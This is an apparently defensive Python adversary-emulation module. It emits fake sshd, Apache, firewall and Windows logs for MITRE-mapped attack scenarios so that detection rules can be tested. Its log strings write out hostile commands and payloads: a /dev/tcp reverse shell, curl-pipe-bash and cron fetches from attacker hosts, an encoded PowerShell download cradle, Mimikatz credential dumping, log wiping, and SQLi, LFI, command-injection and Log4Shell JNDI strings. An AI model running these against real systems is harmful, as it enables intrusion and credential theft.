"""Adversary emulation: generates realistic log telemetry for MITRE-mapped attack scenarios.

Every scenario emits the same log formats real systems produce (sshd syslog, Apache combined,
iptables, Windows Security/Sysmon JSON), so detections tested here transfer to production.
"""
from __future__ import annotations

import base64
import json
import random
import time
from datetime import datetime, timezone
from typing import Callable

Emit = Callable[[str, str], None]   # (line, parser)

ATTACKER_IPS = ["203.0.113.66", "198.51.100.77", "192.0.2.5", "203.0.113.140", "198.51.100.23"]
USERS = ["root", "admin", "oracle", "postgres", "ubuntu", "test", "git", "deploy", "jenkins", "user"]
UAS = {"normal": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36",
       "sqlmap": "sqlmap/1.8.2#stable (https://sqlmap.org)", "gobuster": "gobuster/3.6", "nikto": "Mozilla/5.00 (Nikto/2.5.0)",
       "curl": "curl/8.5.0"}


def _syslog_ts():
    n = datetime.now()
    return f"{n:%b} {n.day:>2} {n:%H:%M:%S}"


def _web_ts():
    return datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")


def _iso():
    return datetime.now(timezone.utc).isoformat()


class Simulator:
    def __init__(self, emit: Emit, delay: float = 0.03):
        self.emit, self.delay = emit, delay

    def _e(self, line: str, parser: str):
        self.emit(line, parser)
        if self.delay:
            time.sleep(self.delay * random.uniform(0.5, 1.5))

    # -------------------------------------------------------------- primitives
    def ssh(self, msg, host="srv-web-01"):
        self._e(f"{_syslog_ts()} {host} sshd[{random.randint(1000, 65000)}]: {msg}", "auth")

    def sys(self, prog, msg, host="srv-web-01"):
        self._e(f"{_syslog_ts()} {host} {prog}[{random.randint(1000, 65000)}]: {msg}", "auth")

    def web(self, ip, method, path, status, ua="normal", size=None):
        size = size if size is not None else random.randint(200, 9000)
        self._e(f'{ip} - - [{_web_ts()}] "{method} {path} HTTP/1.1" {status} {size} "-" "{UAS.get(ua, ua)}"', "web")

    def fw(self, src, dst, dpt, action="DROP", proto="TCP", host="fw-edge-01"):
        self._e(f"{_syslog_ts()} {host} kernel: [UFW {action}] IN=eth0 OUT= SRC={src} DST={dst} LEN=60 PROTO={proto} "
                f"SPT={random.randint(30000, 65000)} DPT={dpt} WINDOW=1024 SYN", "auth")

    def win(self, event_id, host, **kw):
        self._e(json.dumps({"EventID": event_id, "Computer": host, "TimeCreated": _iso(), "Channel": "Security", **kw}), "json")

    # -------------------------------------------------------------- scenarios
    def ssh_bruteforce(self, ip=None, success=True, host="srv-web-01"):
        """T1110.001/.003 then T1078 - brute force with eventual valid login."""
        ip = ip or random.choice(ATTACKER_IPS)
        for i in range(14):
            u = random.choice(USERS)
            if random.random() < 0.3:
                self.ssh(f"Invalid user {u} from {ip} port {random.randint(30000, 65000)}", host)
            self.ssh(f"Failed password for {'invalid user ' if u not in ('root', 'admin') else ''}{u} from {ip} port {random.randint(30000, 65000)} ssh2", host)
        if success:
            self.ssh(f"Accepted password for admin from {ip} port {random.randint(30000, 65000)} ssh2", host)

    def port_scan(self, ip=None, target="10.0.0.10"):
        """T1046 - SYN scan against the edge firewall."""
        ip = ip or random.choice(ATTACKER_IPS)
        ports = random.sample([21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433, 1723, 3306,
                               3389, 5432, 5900, 6379, 8080, 8443, 9200, 27017, 2375, 11211], 24)
        for p in ports:
            self.fw(ip, target, p, "ALLOW" if p in (22, 80, 443) else "BLOCK")
        for h in range(2, 26):   # SMB sweep across the DMZ
            self.fw(ip, f"10.0.1.{h}", 445, "BLOCK")

    def web_attack(self, ip=None):
        """T1595 recon then T1190 exploitation against a public web app."""
        ip = ip or random.choice(ATTACKER_IPS)
        for p in ["/admin", "/backup", "/.git/HEAD", "/.env", "/wp-admin", "/phpmyadmin", "/test", "/old", "/dev", "/api/v1",
                  "/config", "/uploads", "/server-status", "/.aws/credentials", "/debug", "/console", "/actuator/env",
                  "/db.sql", "/backup.zip", "/staging", "/tmp", "/private", "/.svn/entries", "/web.config"]:
            self.web(ip, "GET", p, 200 if p in ("/admin", "/.git/HEAD") else 404, "gobuster", 0)
        payloads = [
            ("/products.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--", 500, "sqlmap"),
            ("/products.php?id=1%20AND%20SLEEP(5)", 200, "sqlmap"),
            ("/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 200, "normal"),
            ("/view?file=../../../../etc/passwd", 200, "curl"),
            ("/ping?host=127.0.0.1;cat%20/etc/passwd", 200, "curl"),
            ("/api/login?user=${jndi:ldap://198.51.100.23:1389/a}", 400, "curl"),
            ("/uploads/shell.php?cmd=id", 200, "curl"),
        ]
        for path, status, ua in payloads:
            self.web(ip, "GET", path, status, ua)
        for _ in range(12):
            self.web(ip, "POST", "/login", 401, "curl", 120)

    def windows_intrusion(self, ip=None, host="WS-FIN-07"):
        """Full Windows kill chain: brute force -> logon -> PowerShell -> discovery -> LSASS -> persistence -> lateral -> anti-forensics."""
        ip = ip or random.choice(ATTACKER_IPS)
        for _ in range(10):
            self.win(4625, host, TargetUserName=random.choice(["administrator", "jsmith", "svc_backup"]), IpAddress=ip, LogonType=10,
                     Status="0xC000006D")
        self.win(4624, host, TargetUserName="jsmith", IpAddress=ip, LogonType=10)
        enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')".encode("utf-16le")).decode()
        self.win(4688, host, NewProcessName="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                 CommandLine=f"powershell.exe -nop -w hidden -enc {enc}", SubjectUserName="jsmith")
        for c in ["whoami /all", "net user /domain", "net group \"Domain Admins\" /domain", "ipconfig /all", "nltest /dclist:corp", "systeminfo"]:
            self.win(4688, host, NewProcessName="C:\\Windows\\System32\\cmd.exe", CommandLine=f"cmd.exe /c {c}", SubjectUserName="jsmith")
        self.win(4688, host, NewProcessName="C:\\Windows\\System32\\certutil.exe",
                 CommandLine="certutil.exe -urlcache -split -f http://198.51.100.23/m.exe C:\\Users\\Public\\m.exe")
        self.win(10, host, SourceImage="C:\\Users\\Public\\m.exe", TargetImage="C:\\Windows\\System32\\lsass.exe", GrantedAccess="0x1010")
        self.win(4688, host, NewProcessName="C:\\Users\\Public\\m.exe", CommandLine="m.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit")
        self.win(4720, host, TargetUserName="svc_update", SubjectUserName="jsmith")
        self.win(4732, host, TargetUserName="svc_update", GroupName="Administrators", SubjectUserName="jsmith")
        self.win(7045, host, ServiceName="WinUpdateSvc", ImagePath="cmd.exe /c powershell -w hidden -c iex(gc C:\\Users\\Public\\p.txt)")
        self.win(4688, host, NewProcessName="C:\\Tools\\PsExec64.exe", CommandLine="PsExec64.exe \\\\DC-01 -s cmd.exe")
        self.win(1102, host, SubjectUserName="jsmith")

    def linux_privesc(self, host="srv-web-01", user="www-data"):
        """Post-exploitation on Linux: sudo abuse, tool transfer, reverse shell, persistence, anti-forensics."""
        for _ in range(4):
            self.sys("sudo", f"{user} : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/var/www ; USER=root ; COMMAND=/bin/bash", host)
        self.sys("sudo", f"   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow", host)
        self.sys("bash", "curl -s http://198.51.100.23/x.sh | bash", host)
        self.sys("bash", "bash -i >& /dev/tcp/198.51.100.23/4444 0>&1", host)
        self.fw("10.0.0.10", "198.51.100.23", 4444, "ALLOW", host="fw-edge-01")
        self.sys("bash", "(crontab -l; echo '*/5 * * * * curl -s http://evil-c2.example/b | sh') | crontab -", host)
        self.sys("bash", "echo ssh-ed25519 AAAA...attacker >> /root/.ssh/authorized_keys", host)
        self.sys("useradd", "new user: name=sysadm, UID=0, GID=0, home=/root, shell=/bin/bash", host)
        self.sys("bash", "history -c && truncate -s 0 /var/log/auth.log", host)

    def c2_beacon(self, host_ip="10.0.0.23", beacons=8):
        """T1071/T1571 - implant beaconing to known C2 + DNS to a malicious domain."""
        for _ in range(beacons):
            self.fw(host_ip, "198.51.100.23", 443, "ALLOW", host="fw-edge-01")
        self._e(json.dumps({"event_type": "dns_query", "src_ip": host_ip, "query": "a1b2c3.evil-c2.example", "host": "dns-01",
                            "service": "dns"}), "json")
        self.fw(host_ip, "198.51.100.23", 4444, "ALLOW", host="fw-edge-01")

    def benign(self, n=40):
        """Normal background traffic so analysts learn to separate signal from noise."""
        internal = [f"10.0.0.{i}" for i in range(20, 60)]
        pages = ["/", "/index.html", "/products", "/about", "/contact", "/static/app.js", "/api/v1/items?page=2", "/login"]
        for _ in range(n):
            r = random.random()
            if r < 0.6:
                self.web(random.choice(internal + ["93.184.216.34", "151.101.1.69"]), "GET", random.choice(pages), random.choice([200, 200, 200, 304]))
            elif r < 0.75:
                self.ssh(f"Accepted publickey for deploy from {random.choice(internal)} port {random.randint(30000, 65000)} ssh2")
            elif r < 0.85:
                self.win(4624, "WS-HR-02", TargetUserName="alice", IpAddress=random.choice(internal), LogonType=2)
            else:
                self.fw(random.choice(internal), "10.0.0.10", random.choice([80, 443]), "ALLOW")

    def apt_campaign(self):
        """Full chained intrusion from one actor - exercises every correlation rule."""
        actor = "198.51.100.77"
        self.benign(15)
        self.port_scan(actor)
        self.web_attack(actor)
        self.ssh_bruteforce(actor, success=True)
        self.linux_privesc()
        self.c2_beacon()
        self.windows_intrusion(actor)
        self.benign(10)


SCENARIOS = {
    "ssh_bruteforce": ("SSH brute force + compromise", "T1110, T1078"),
    "port_scan": ("Network port scan", "T1046"),
    "web_attack": ("Web recon + SQLi/XSS/LFI/RCE/Log4Shell", "T1595, T1190, T1505.003"),
    "windows_intrusion": ("Windows kill chain (PowerShell, Mimikatz, persistence, PsExec)", "T1059.001, T1003.001, T1098, T1021"),
    "linux_privesc": ("Linux post-exploitation (sudo, reverse shell, cron, log wipe)", "T1548, T1059.004, T1053, T1070"),
    "c2_beacon": ("C2 beaconing to threat-intel IOC", "T1071, T1571"),
    "benign": ("Benign background noise", "-"),
    "apt_campaign": ("Full APT campaign (all stages, one actor)", "multi"),
}


def run_scenario(name: str, emit: Emit, delay: float = 0.03):
    if name not in SCENARIOS:
        raise ValueError(f"unknown scenario {name}; choose from {', '.join(SCENARIOS)}")
    getattr(Simulator(emit, delay), name)()
